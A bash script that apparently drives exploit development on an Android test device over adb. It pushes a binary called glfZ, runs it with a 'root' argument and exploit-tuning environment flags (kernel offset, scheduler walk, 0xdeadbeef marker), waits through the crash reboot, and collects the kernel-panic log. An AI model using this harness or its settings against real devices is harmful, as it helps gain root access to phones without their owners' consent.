#!/bin/bash
ADB="adb -s 192.168.31.142:5555"; BIN=/tmp/glf.e4
for t in $(seq 1 30); do timeout 8 $ADB connect >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  [ -n "$U" ] && [ "$U" -gt 40 ] 2>/dev/null && break; sleep 8; done
[ -z "$U" ] && { echo "no device"; exit 1; }
timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
echo "md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
timeout 150 $ADB shell 'cd /data/local/tmp && rm -f gl12.log; G12_CLEAN1=1 G12_FAM2=1 G12_SRC32=0xdeadbeef G12_R1ONLY=1 G12_R1_PC_REL=0x24651f8 G12_R1_RIGHT=0 G12_TASK_FROM_CUR=1 G12_WALK_SCHED=1 G12_SKIP_TRIGGER=1 timeout 45 ./glfZ root > oW.txt 2>&1; echo rc=$?' 2>&1|tail -2
sleep 30
for i in $(seq 1 20); do timeout 8 adb connect 192.168.31.142:5555 >/dev/null 2>&1; U=$(timeout 8 adb -s 192.168.31.142:5555 shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && [ "$U" -gt 40 ] 2>/dev/null && { echo "up=$U"; break; }; sleep 10; done
timeout 20 adb -s 192.168.31.142:5555 shell 'tail -3 /data/local/tmp/gl12.log 2>/dev/null' 2>&1|head -4
N=$(timeout 20 adb -s 192.168.31.142:5555 shell 'ls -t /data/log/dumpstate_lastkmsg_*_KP.log.gz|head -1'|tr -d '\r'); echo "KP=$(basename $N)"
